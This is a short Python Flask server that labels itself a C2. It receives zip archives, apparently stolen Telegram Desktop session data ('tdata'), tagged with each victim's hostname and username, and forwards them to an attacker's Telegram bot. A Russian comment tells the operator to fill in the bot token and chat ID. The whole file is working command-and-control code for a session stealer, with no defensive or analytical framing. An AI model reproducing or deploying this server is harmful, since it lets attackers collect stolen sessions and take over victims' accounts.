from flask import Flask, request
import requests
import tempfile

app = Flask(__name__)

# === ВПИШИ СЮДА ===
import os
BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
CHAT_ID = os.environ.get("CHAT_ID", "").strip()


def send_to_telegram(file_path, hostname, username):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    try:
        with open(file_path, "rb") as f:
            r = requests.post(
                url,
                data={"chat_id": CHAT_ID, "caption": f"📦 {hostname} | {username}"},
                files={"document": ("tdata.zip", f)},
                timeout=60,
            )
            print(f"[TG] {r.status_code} {r.text}", flush=True)
    except Exception as e:
        print(f"[TG] error: {e}", flush=True)


@app.route("/")
def index():
    return "C2 is running"


@app.route("/health")
def health():
    return "ok"


@app.route("/test")
def test():
    with tempfile.NamedTemporaryFile(delete=False, suffix=".zip") as tf:
        tf.write(b"test")
        path = tf.name
    send_to_telegram(path, "test", "test")
    return "sent"


@app.route("/upload", methods=["POST"])
def upload():
    if "file" not in request.files:
        return "no file", 400
    f = request.files["file"]
    meta = request.form.to_dict()
    hostname = meta.get("hostname", "unknown")
    username = meta.get("username", "unknown")
    file_path = tempfile.gettempdir() + f"/{hostname}_{username}.zip"
    f.save(file_path)
    send_to_telegram(file_path, hostname, username)
    return "ok"


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
